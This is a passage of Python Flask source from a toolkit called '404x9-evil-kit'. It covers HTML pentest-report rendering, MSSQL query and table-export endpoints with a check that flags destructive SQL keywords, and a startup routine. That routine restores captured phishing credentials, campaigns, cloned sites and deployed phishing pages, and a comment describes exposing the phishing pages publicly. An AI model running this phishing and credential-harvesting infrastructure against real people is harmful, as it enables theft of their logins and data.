        parsed_sec = f'''<div class="section">
      <div class="sec-hdr">OUTPUT PARSED</div>
      <div class="sec-body parsed-wrap">{parsed_html[:300000]}</div>
    </div>'''

    ap_js = '<script>window.onload=()=>setTimeout(()=>window.print(),800)</script>' if auto_print else ''
    raw_lines = len(raw.splitlines())

    return f'''<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>PENTEST REPORT — {esc(tool)} — {esc(ts)}</title>
<style>
:root{{--g:#00ff88;--g2:#4dc880;--bg:#030604;--bg2:#050a06;--brd:#163019;--txt:#c8ffdc;--mut:#3d8a56;--red:#ff4f4f;--yellow:#f5c542;--cyan:#00d8ff;--blue:#4da6ff}}
*{{box-sizing:border-box;margin:0;padding:0}}
body{{font-family:'JetBrains Mono',Consolas,'Courier New',monospace;background:var(--bg);color:var(--txt);font-size:13px;line-height:1.6}}
a{{color:var(--cyan)}}
.page{{max-width:1080px;margin:16px auto;background:var(--bg2);border:1px solid var(--brd);border-radius:4px;overflow:hidden;box-shadow:0 0 40px rgba(0,0,0,.8)}}
.hdr{{background:linear-gradient(135deg,#030a04,#081208);padding:24px 28px;border-bottom:1px solid var(--brd)}}
.hdr-title{{font-size:22px;color:var(--g);font-weight:700;letter-spacing:5px;text-shadow:0 0 16px rgba(0,255,136,.3);margin-bottom:5px}}
.hdr-sub{{font-size:11px;color:var(--mut);letter-spacing:2px}}
.body{{padding:18px 24px}}
.cards{{display:grid;grid-template-columns:repeat(auto-fill,minmax(160px,1fr));gap:8px;margin-bottom:18px}}
.card{{background:#020503;border:1px solid #0f1e10;border-radius:3px;padding:8px 12px}}
.card-lbl{{font-size:9px;color:var(--mut);letter-spacing:2px;text-transform:uppercase;margin-bottom:2px}}
.card-val{{font-size:15px;font-weight:700;word-break:break-all}}
.cv-g{{color:var(--g)}}.cv-c{{color:var(--cyan)}}.cv-r{{color:var(--red)}}.cv-y{{color:var(--yellow)}}.cv-w{{color:var(--txt)}}
.sum-box{{background:#010401;border-left:3px solid var(--g);padding:10px 14px;margin-bottom:14px;border-radius:0 3px 3px 0;font-size:13px;color:var(--txt);line-height:1.7}}
.section{{border:1px solid #0f1e10;border-radius:3px;overflow:hidden;margin-bottom:12px}}
.sec-hdr{{background:#030803;padding:7px 14px;font-size:10px;font-weight:700;color:var(--mut);letter-spacing:3px;text-transform:uppercase;border-bottom:1px solid #0f1e10}}
.sec-body{{padding:10px 14px;background:#020402}}
table.t{{width:100%;border-collapse:collapse}}
table.t td{{padding:5px 8px;border-bottom:1px solid #0a1209;font-size:12px;vertical-align:top;color:var(--txt)}}
.td-lbl{{color:var(--mut);width:130px;white-space:nowrap;font-size:11px;letter-spacing:1px}}
.flist{{list-style:none;padding:0;margin:0}}
.flist li{{padding:3px 0;font-size:12px;border-bottom:1px solid #080e09;word-break:break-all;line-height:1.6}}
.li-find{{color:var(--g);padding-left:8px;border-left:2px solid var(--g)}}
.li-ind{{color:var(--cyan);padding-left:8px;border-left:2px solid var(--cyan)}}
.li-err{{color:var(--red);padding-left:8px;border-left:2px solid var(--red)}}
.li-evd{{color:var(--yellow);padding-left:8px;border-left:2px solid var(--yellow)}}
.bdg{{display:inline-block;font-size:9px;padding:1px 6px;border-radius:2px;font-weight:700;margin-left:6px;letter-spacing:1px}}
.bdg-g{{background:#0a1a0a;color:var(--g);border:1px solid #1a3a1a}}
.bdg-c{{background:#01090e;color:var(--cyan);border:1px solid #0a1e2e}}
.bdg-r{{background:#0e0a0a;color:var(--red);border:1px solid #280e0e}}
.bdg-y{{background:#0e0d00;color:var(--yellow);border:1px solid #281e00}}
.code{{font-family:'JetBrains Mono',Consolas,'Courier New',monospace;font-size:11px;color:#8acc90;background:#010301;padding:10px;border-radius:2px;white-space:pre-wrap;word-break:break-all;max-height:600px;overflow-y:auto;line-height:1.55}}
.none-msg{{color:var(--mut);font-size:12px;padding:6px 0}}
.footer{{background:#030703;padding:9px 24px;font-size:10px;color:var(--mut);letter-spacing:2px;border-top:1px solid var(--brd)}}
/* ── Parsed HTML embed ── */
.parsed-wrap{{font-size:12px;overflow-x:auto;line-height:1.6;font-family:'JetBrains Mono',Consolas,'Courier New',monospace}}
.parsed-wrap table{{border-collapse:collapse;width:100%;margin:6px 0;font-size:11px}}
.parsed-wrap td,.parsed-wrap th{{border:1px solid #1a3a1a;padding:4px 8px;color:var(--txt);vertical-align:top;word-break:break-word}}
.parsed-wrap th{{background:#030803;color:var(--mut);font-size:10px;letter-spacing:1px;font-weight:700;text-transform:uppercase}}
.parsed-wrap tr:nth-child(even) td{{background:#010301}}
.parsed-wrap ul,.parsed-wrap ol{{padding-left:18px;margin:4px 0}}
.parsed-wrap li{{padding:2px 0;font-size:12px;line-height:1.7}}
.parsed-wrap pre{{white-space:pre-wrap;word-break:break-all;font-size:11px;margin:4px 0}}
.parsed-wrap div{{margin:1px 0}}
@media print{{
  :root{{--bg:#fff;--bg2:#fff;--txt:#111;--g:#1a6e33;--mut:#555;--cyan:#0a5a7a;--red:#8a1a1a;--yellow:#7a5a00;--brd:#ddd}}
  body{{background:#fff;color:#111}}
  .page{{box-shadow:none;margin:0;border-radius:0;max-width:none;border:none}}
  .hdr{{background:#f0f6f1 !important;border-bottom:2px solid #ccc}}
  .hdr-title{{color:#1a6e33 !important;text-shadow:none}}
  .sec-hdr{{background:#f0f6f1 !important;color:#333 !important}}
  .sec-body{{background:#fafff8 !important}}
  .code{{background:#f4f8f4 !important;color:#1a2a1a !important;max-height:none !important;overflow:visible !important}}
  .card{{background:#f7fdf8 !important;border-color:#c8e5ce !important}}
  .sum-box{{background:#f7fdf8 !important;border-color:#2da84c !important}}
  .parsed-wrap{{color:#111 !important}}
  .parsed-wrap td,.parsed-wrap th{{border-color:#ccc !important;color:#111 !important;background:#fff !important}}
  .parsed-wrap th{{background:#f0f6f1 !important;color:#333 !important}}
  .parsed-wrap tr:nth-child(even) td{{background:#f8fdf8 !important}}
  .parsed-wrap span{{color:#111 !important}}
  .parsed-wrap *{{color:#111 !important}}
}}
</style>{ap_js}
</head>
<body>
<div class="page">
  <div class="hdr">
    <div class="hdr-title">PENTEST REPORT</div>
    <div class="hdr-sub">404x9-evil-kit &nbsp;·&nbsp; by @xfraylin &nbsp;·&nbsp; {esc(ts)} &nbsp;·&nbsp; ID: {esc(r['id'])}</div>
  </div>
  <div class="body">
    <div class="cards">
      <div class="card"><div class="card-lbl">Herramienta</div><div class="card-val cv-g">{esc(tool)}</div></div>
      <div class="card"><div class="card-lbl">Target</div><div class="card-val cv-w" style="font-size:12px">{esc(target or '—')}</div></div>
      <div class="card"><div class="card-lbl">Hallazgos</div><div class="card-val cv-g">{len(finds)}</div></div>
      <div class="card"><div class="card-lbl">Indicadores</div><div class="card-val cv-c">{len(inds)}</div></div>
      <div class="card"><div class="card-lbl">Errores</div><div class="card-val cv-r">{len(errs)}</div></div>
      <div class="card"><div class="card-lbl">Evidencia</div><div class="card-val cv-y">{len(evids)}</div></div>
    </div>

    <div class="section">
      <div class="sec-hdr">Detalles de Ejecución</div>
      <div class="sec-body">
        <table class="t">
          <tr><td class="td-lbl">Comando</td><td style="color:var(--cyan);font-size:11px">{esc(cmd)}</td></tr>
          <tr><td class="td-lbl">Credenciales</td><td><table class="t">{cred_rows}</table></td></tr>
        </table>
      </div>
    </div>

    <div class="sum-box"><span style="color:var(--g);font-weight:700">Resumen:</span> {esc(summary)}</div>

    <div class="section">
      <div class="sec-hdr">Hallazgos <span class="bdg bdg-g">{len(finds)}</span></div>
      <div class="sec-body">{mk_list(finds,'find')}</div>
    </div>
    <div class="section">
      <div class="sec-hdr">Indicadores <span class="bdg bdg-c">{len(inds)}</span></div>
      <div class="sec-body">{mk_list(inds,'ind')}</div>
    </div>
    <div class="section">
      <div class="sec-hdr">Errores <span class="bdg bdg-r">{len(errs)}</span></div>
      <div class="sec-body">{mk_list(errs,'err')}</div>
    </div>
    <div class="section">
      <div class="sec-hdr">Evidencia <span class="bdg bdg-y">{len(evids)}</span></div>
      <div class="sec-body">{mk_list(evids,'evd')}</div>
    </div>

    {parsed_sec}

    <div class="section">
      <div class="sec-hdr">Output RAW Completo <span class="bdg" style="background:#060d07;color:var(--mut);border:1px solid var(--brd)">{raw_lines} líneas</span></div>
      <div class="sec-body"><pre class="code">{esc(raw[:80000])}</pre></div>
    </div>
  </div>
  <div class="footer">404x9-evil-kit &nbsp;·&nbsp; by @xfraylin &nbsp;·&nbsp; {esc(ts)}</div>
</div>
</body></html>'''

# ── MSSQL / SQLCMD backend ───────────────────────────────────────────────────

@app.route('/api/mssql/run', methods=['POST'])
def api_mssql_run():
    """Build and stream a sqlcmd query via SSE. Password is sent via env var."""
    data   = request.json or {}
    conn   = data.get('conn', {})
    sql    = (data.get('sql') or '').strip()
    action = (data.get('action') or '').strip()
    params = data.get('params') or {}

    try:
        if not sql and action:
            sql = mssql_build_query(action, params)
        if not sql:
            return jsonify({'error': 'SQL requerido'}), 400
        if mssql_is_dangerous(sql) and not data.get('confirm_dangerous'):
            return jsonify({'error': 'Consulta potencialmente destructiva '
                            '(DROP/DELETE/UPDATE/TRUNCATE/KILL). Reenvía con '
                            'confirm_dangerous=true para ejecutar.',
                            'needs_confirmation': True}), 409
        display, argv, env = mssql_build_cmd(conn, sql)
    except ValueError as e:
        return jsonify({'error': str(e)}), 400

    job_id  = f"mssql_{int(time.time()*1000)}_{os.getpid()}"
    run_command(job_id, display, env_extra=env)
    return jsonify({'job_id': job_id, 'cmd_display': display})


@app.route('/api/mssql/query', methods=['POST'])
def api_mssql_query():
    """Run a query synchronously and return structured JSON (for dropdown auto-load)."""
    data   = request.json or {}
    conn   = data.get('conn', {})
    sql    = (data.get('sql') or '').strip()
    action = (data.get('action') or '').strip()
    params = data.get('params') or {}

    try:
        if not sql and action:
            sql = mssql_build_query(action, params)
        if not sql:
            return jsonify({'ok': False, 'error': 'SQL requerido'}), 400
        if mssql_is_dangerous(sql) and not data.get('confirm_dangerous'):
            return jsonify({'ok': False, 'needs_confirmation': True,
                            'error': 'Consulta potencialmente destructiva. '
                            'Reenvía con confirm_dangerous=true para ejecutar.'}), 409
    except ValueError as e:
        return jsonify({'ok': False, 'error': str(e)}), 400

    result = mssql_query_sync(conn, sql, timeout=15)
    return jsonify(result)


@app.route('/api/mssql/check', methods=['POST'])
def api_mssql_check():
    """Check sqlcmd installation, ODBC drivers, and TCP port connectivity."""
    data = request.json or {}
    what = data.get('check', 'all')
    result = {}
    if what in ('sqlcmd', 'all'):
        result['sqlcmd'] = check_sqlcmd_installed()
    if what in ('odbc', 'all'):
        result['odbc'] = check_odbc_drivers()
    if what in ('port', 'all'):
        host = (data.get('host') or '').strip()
        port = data.get('port', 1433)
        if host:
            try:
                result['port'] = mssql_check_port(host, int(port))
            except Exception as e:
                result['port'] = {'open': False, 'error': str(e)}
    return jsonify(result)


@app.route('/api/mssql/export', methods=['POST'])
def api_mssql_export():
    """Export a query result to a CSV file under /tmp and return the path."""
    data   = request.json or {}
    conn   = data.get('conn', {})
    sql    = (data.get('sql') or '').strip()
    action = (data.get('action') or 'export_table_csv').strip()
    params = data.get('params') or {}

    try:
        if not sql and action:
            sql = mssql_build_query(action, params)
        ts    = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
        fname = f"/tmp/mssql_export_{ts}.csv"
        display, argv, env = mssql_build_cmd(conn, sql, output_file=fname)
    except ValueError as e:
        return jsonify({'error': str(e)}), 400

    env_full = os.environ.copy()
    env_full.update(env)
    try:
        r = subprocess.run(argv, capture_output=True, text=True, timeout=30, env=env_full)
        if r.returncode != 0:
            return jsonify({'error': (r.stderr or r.stdout or 'Error desconocido').strip()}), 500
        size = os.path.getsize(fname) if os.path.isfile(fname) else 0
        return jsonify({'ok': True, 'path': fname, 'size': size})
    except subprocess.TimeoutExpired:
        return jsonify({'error': 'Timeout durante exportacion'}), 500
    except Exception as e:
        return jsonify({'error': str(e)}), 500


@app.route('/api/mssql/export/download', methods=['POST'])
def api_mssql_export_download():
    """Export table to CSV and send it directly as a browser download."""
    import io
    data   = request.json or {}
    conn   = data.get('conn', {})
    params = data.get('params') or {}
    sql    = (data.get('sql') or '').strip()

    try:
        if not sql:
            sql = mssql_build_query('export_table_csv', params)
        result = mssql_query_sync(conn, sql, timeout=60)
    except ValueError as e:
        return jsonify({'error': str(e)}), 400

    if not result.get('ok'):
        return jsonify({'error': result.get('error', 'Query failed')}), 500

    rows    = result.get('rows', [])
    headers = result.get('headers', [])
    if not headers and rows:
        headers = [k for k in rows[0].keys() if k != '_raw']

    def _esc(v):
        v = str(v) if v is not None else ''
        if any(c in v for c in (',', '"', '\n', '\r')):
            v = '"' + v.replace('"', '""') + '"'
        return v

    buf = io.StringIO()
    buf.write(','.join(headers) + '\r\n')
    for row in rows:
        buf.write(','.join(_esc(row.get(c, '')) for c in headers) + '\r\n')

    table_name = params.get('table', 'export')
    from flask import send_file as _send_file
    return _send_file(
        io.BytesIO(buf.getvalue().encode('utf-8-sig')),
        mimetype='text/csv',
        as_attachment=True,
        download_name=f"{table_name}.csv",
    )


def _restore_state():
    """Restore persisted state on server startup."""
    s = _load_state()
    if not s:
        return

    if 'phish_creds' in s:
        with phish_lock:
            phish_creds.extend(s['phish_creds'])

    if 'campaigns' in s:
        with camp_lock:
            campaigns.update(s['campaigns'])

    if 'phish_tracking' in s:
        with track_lock:
            phish_tracking.update(s['phish_tracking'])

    if 'cloned_sites' in s:
        with clone_lock:
            cloned_sites.update(s['cloned_sites'])

    if 'deployed_pages' in s:
        with deploy_lock:
            deployed_pages.update(s['deployed_pages'])

    if 'tg_config' in s:
        with _tg_lock:
            _tg_config.update(s['tg_config'])

    print(f'[state] restored: {len(s.get("campaigns",{}))} campaigns, '
          f'{len(s.get("phish_creds",[]))} creds, '
          f'{len(s.get("deployed_pages",{}))} pages, '
          f'tg={"on" if s.get("tg_config",{}).get("enabled") else "off"}')
    _rpt_load()

if __name__ == '__main__':
    _restore_state()
    banner = r"""
  _  _    ___  _  _  _  _  ___  ___  _ __      _  _     _
 | || |  / _ \| || |_( )/ _|/ _ \| __|\ V /    | || |__ (_)_
 | \| | | (_) | \/ / |/\__ \ (_) | _|  > <     | / / _|| | _|  
  \_,_|  \___/ \__/  |_||___/\___/|___/_/\_\    \_/\__||_|___|

  404x9-evil-kit  ·  by @xfraylin
  URL   → http://localhost:5000
  Press Ctrl+C to stop
"""
    print(banner)
    # Local-only by default. Override with X9_BIND=0.0.0.0 to self-host the
    # public phishing pages directly (also set X9_ALLOW_ANY_HOST=1 then).
    bind = os.environ.get('X9_BIND', '127.0.0.1')
    app.run(host=bind, port=5000, debug=False, threaded=True)
